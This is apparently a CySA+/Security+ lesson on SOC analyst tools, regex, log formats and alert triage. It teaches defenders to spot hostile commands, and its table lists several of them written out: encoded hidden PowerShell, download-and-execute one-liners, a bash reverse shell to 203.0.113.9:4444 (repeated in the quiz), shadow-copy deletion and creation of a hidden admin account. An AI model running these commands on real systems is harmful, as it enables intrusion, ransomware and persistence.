---
id: lesson.sec_security_operations.part3
topic: sec.security_operations
part: 3
title: "The analyst's toolbox: packets, logs, reputation, files and scripts"
est_minutes: 40
objectives: [cert.comptia_cysa_plus:1.3, cert.comptia_security_plus:4.8]
sources:
  - https://lecbyo.files.cmp.optimizely.com/download/68b1eae88e5011f08868a275d699e612
  - https://lecbyo.files.cmp.optimizely.com/download/77f3bd3223ac11f180820e495f189928
  - https://github.com/gchq/CyberChef
  - https://www.wireshark.org/docs/
  - https://www.tcpdump.org/manpages/tcpdump.1.html
  - https://www.snort.org/
  - https://docs.suricata.io/
  - https://docs.zeek.org/en/master/
  - https://otx.alienvault.com/
  - https://www.misp-project.org/
  - https://github.com/OpenCTI-Platform/opencti
  - https://www.rfc-editor.org/rfc/rfc3912
  - https://www.abuseipdb.com/about
  - https://docs.virustotal.com/docs/how-it-works
  - https://yara.readthedocs.io/
  - https://github.com/cuckoosandbox/cuckoo
  - https://mxtoolbox.com/EmailHeaders.aspx
  - https://www.rfc-editor.org/rfc/rfc8259
  - https://www.w3.org/TR/xml/
  - https://yaml.org/spec/1.2.2/
  - https://learn.microsoft.com/en-us/windows/win32/wes/windows-event-log
  - https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.diagnostics/get-winevent
---

## Learn
CySA+ objective 1.3 is a "given a scenario, use tools" objective: the exam shows you output (a packet, a log
line, a command) and asks which tool fits or what the output means. Learn each tool by **the question it
answers**.

**Analogy (IT support):** a help-desk tech has a multimeter, a cable tester, a loopback plug and remote
desktop. Nobody asks "which is best": you pick the one that answers the question in front of you. The SOC
toolbox is the same.

### Tools by question (CySA+ 1.3)
| Question | Tool family | Named tools |
| --- | --- | --- |
| "This string looks encoded. What does it say?" | **Decoding/parsing** | **CyberChef** (GCHQ's browser "Cyber Swiss Army Knife": chain operations like From Base64, Gunzip, XOR, defang URLs) |
| "What exactly crossed the wire?" | **Packet analysis** | **Wireshark** (GUI, deep protocol decoding, "Follow TCP stream"); **tcpdump** (command-line capture with BPF filters such as `host 10.0.0.5 and port 53`) |
| "Does this traffic match a known attack?" | Signature IDS/IPS | **Snort** and **Suricata** (rule-based; Suricata is multi-threaded and also logs protocol metadata as JSON) |
| "Give me a record of every connection, DNS query and HTTP request" | Network security monitor | **Zeek** (formerly Bro): writes structured logs such as `conn.log`, `dns.log`, `http.log` rather than just alerts |
| "What happened across all systems?" | **Log analysis** | **SIEM**: search, correlation rules, timelines |
| "Has anyone else seen this indicator?" | **Threat-intelligence platforms** | **OTX** (AlienVault Open Threat Exchange: community "pulses"); **MISP** (Malware Information Sharing Platform: self-hosted sharing of events and indicators); **OpenCTI** (Open Cyber Threat Intelligence: a knowledge graph of actors, malware and indicators built on STIX) |
| "What did this process do on the host?" | **Endpoint security** | **EDR** (endpoint detection and response: records process trees, file and network activity, can isolate a host); **XDR** (extended detection and response: correlates endpoint, email, identity, network and cloud telemetry); **MDM** for mobile device state |
| "Is this domain or IP known-bad, and who owns it?" | **Domain and IP reputation** | **WHOIS** (registration data: registrar, creation date; a domain registered yesterday is suspicious); **AbuseIPDB** (community abuse reports per IP); **GEO-IP** (geolocation of an address: approximate, and VPNs fool it) |
| "What is this file?" | **File analysis** | **strings** (prints readable text in a binary: URLs, IPs, commands); **VirusTotal** (scans a hash or file with many engines; searching by **hash** avoids uploading a confidential file, since submitted files' contents may be shared with VirusTotal's paying customers); **YARA** (pattern rules for files: strings plus a condition) |
| "What does it do when it runs?" | **Sandboxing** | **Joe Sandbox** (commercial, with a cloud service); **Cuckoo Sandbox** (open source; the original repository was archived in 2021). Run the sample in an isolated VM and record files, registry, processes and network calls. Some malware detects sandboxes and stays quiet. |
| "Does this line match a pattern?" | **Pattern recognition** | **Regular expressions**; **interpreting suspicious commands** |
| "Is this email genuine?" | **Email analysis** | **MXToolbox** (header analyzer, SPF/DKIM/DMARC and blocklist checks) |
| "Is this user behaving unlike themselves?" | **UEBA** (user and entity behavior analytics) | Baselines normal behavior per user/host and scores deviations; **OpenUBA** is an open-source example |

### Pattern recognition
Regular expressions (regex) describe text patterns:
- `\b(?:\d{1,3}\.){3}\d{1,3}\b` matches IPv4-looking strings (it also accepts 999.1.1.1, so validate after).
- `[A-Za-z0-9+/]{40,}={0,2}` finds long Base64 blobs.
- `(?i)-e(nc(odedcommand)?)?\s` catches PowerShell's encoded-command switch in any capitalization.

Suspicious commands to recognize:
| Command | Why it's suspicious |
| --- | --- |
| `powershell -nop -w hidden -enc SQBFAFgA...` | No profile, hidden window, Base64 command. Decode it (PowerShell uses UTF-16LE: CyberChef "From Base64" then "Decode text UTF-16LE"). |
| `IEX (New-Object Net.WebClient).DownloadString('http://...')` | Downloads a script and runs it in memory (`IEX` = Invoke-Expression): fileless. |
| `certutil -urlcache -split -f http://x/a.exe a.exe` | LOLBin download. |
| `bash -i >& /dev/tcp/203.0.113.9/4444 0>&1` | Linux reverse shell: sends an interactive shell to the attacker. |
| `curl http://x/s.sh \| sh` | Pipes a downloaded script straight into the shell. |
| `vssadmin delete shadows /all /quiet` | Deletes Windows backup snapshots: a ransomware precursor. |
| `net user backup P@ss /add` then `net localgroup administrators backup /add` | Creates a hidden admin account. |

### File formats (CySA+ 1.3)
| Format | Looks like | Where you see it |
| --- | --- | --- |
| **JSON** | `{"src_ip": "10.0.0.5", "action": "deny"}` | Cloud audit logs, EDR and API output, Suricata EVE logs |
| **XML** | `<Event><EventID>4625</EventID></Event>` | Windows event data when rendered, SAML, older APIs |
| **YAML** | `detection:` / `  selection:` (indentation matters) | Detection rules (for example Sigma), config files, Kubernetes manifests |
| **EVTX** | Binary file, not readable in a text editor | Windows event log files (`Security.evtx`); open with Event Viewer or PowerShell `Get-WinEvent` |

### Scripting (CySA+ 1.3) and log parsing (Security+ 4.8)
You don't need to be a programmer; you need to read and adapt short scripts.
- **Shell script** (Linux): chain `grep`, `awk`, `sort`, `uniq -c` to filter, count and rank.
- **PowerShell** (Windows): `Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625}` pulls failed logons
  from the live log or an `.evtx` file (`-Path`).
- **Python:** the `json` and `re` modules parse logs; good for anything bigger than a one-liner.

## Example: from alert to verdict in five tools
An EDR alert: `excel.exe` spawned `powershell.exe -w hidden -enc JABjAD0A...`.
1. **CyberChef:** From Base64, then UTF-16LE decode shows a download from `hxxp://invoice-docs[.]top/p.ps1`
   (defanged so nobody clicks it).
2. **WHOIS:** domain created four days ago. **AbuseIPDB:** its IP has many recent reports.
3. **OTX/MISP:** the domain appears in a pulse about a known loader campaign.
4. **SIEM / Zeek `dns.log`:** two other hosts resolved the same domain this morning, so scope is three hosts, not one.
5. **EDR:** isolate the three hosts; pull the downloaded file's hash and check **VirusTotal** by hash.
Verdict: true positive, malicious macro document, three affected hosts. Next: incident response.

## Practice
1. Which tool writes `conn.log` and `dns.log` instead of signature alerts?
2. You have a confidential internal file you think is malware. Why search VirusTotal by hash rather than upload it?
3. Which tool lets you write a rule like "file contains the string `evil_loader` and is under 500 KB"?
4. `Security.evtx` was copied from a suspect laptop. Name a tool to read it on Windows.
5. What does `bash -i >& /dev/tcp/203.0.113.9/4444 0>&1` do?
6. Which tool family scores how unusual a user's behavior is compared with their own baseline?

*Answers:* Zeek · submitted files' contents may be shared with premium VirusTotal customers, so you could leak the data; a hash reveals nothing · YARA · Event Viewer or PowerShell `Get-WinEvent -Path` · opens a reverse shell to 203.0.113.9 on port 4444 · UEBA.

## Apply it
Practice log parsing on your own machine (no attacking anyone):
```bash
# Top 10 programs writing to the journal today: grouping and counting
journalctl --since today -o json | python3 -c '
import sys, json, collections
c = collections.Counter(json.loads(l).get("SYSLOG_IDENTIFIER", "?") for l in sys.stdin)
for name, n in c.most_common(10): print(n, name)'
```
Then:
1. Run `journalctl -n 1 -o json-pretty` and name three fields a SIEM would map (time, host, message).
2. Open CyberChef (gchq.github.io/CyberChef), encode `Get-Date` with "Encode text UTF-16LE" then "To Base64",
   and run `powershell -enc <result>` if you have PowerShell (`pwsh` is in nixpkgs) to see why attackers like it.
3. Write a regex that matches the IPv4 addresses in `ss -tn` output and test it with `grep -oE`.

## Bridges
`linux.shell_scripting` and `web.python_basics` are the skills behind these one-liners: CySA+ expects you to read
Python, PowerShell and shell. Wireshark and tcpdump come from `net.troubleshooting_tools`; here you use them to
prove malice rather than fix latency.

## Summary
- Pick tools by question: decode (CyberChef), packets (Wireshark/tcpdump), signatures (Snort/Suricata), connection logs (Zeek), correlation (SIEM).
- Reputation: WHOIS (registration age), AbuseIPDB, GEO-IP; intel platforms: OTX, MISP, OpenCTI.
- Files: strings, VirusTotal (search by hash), YARA rules, sandboxes (Joe, Cuckoo) for behavior.
- Recognize encoded PowerShell, download-and-execute, reverse shells and shadow-copy deletion.
- Formats: JSON, XML, YAML, binary EVTX; parse with shell, PowerShell or Python by filtering, counting, sorting and correlating.
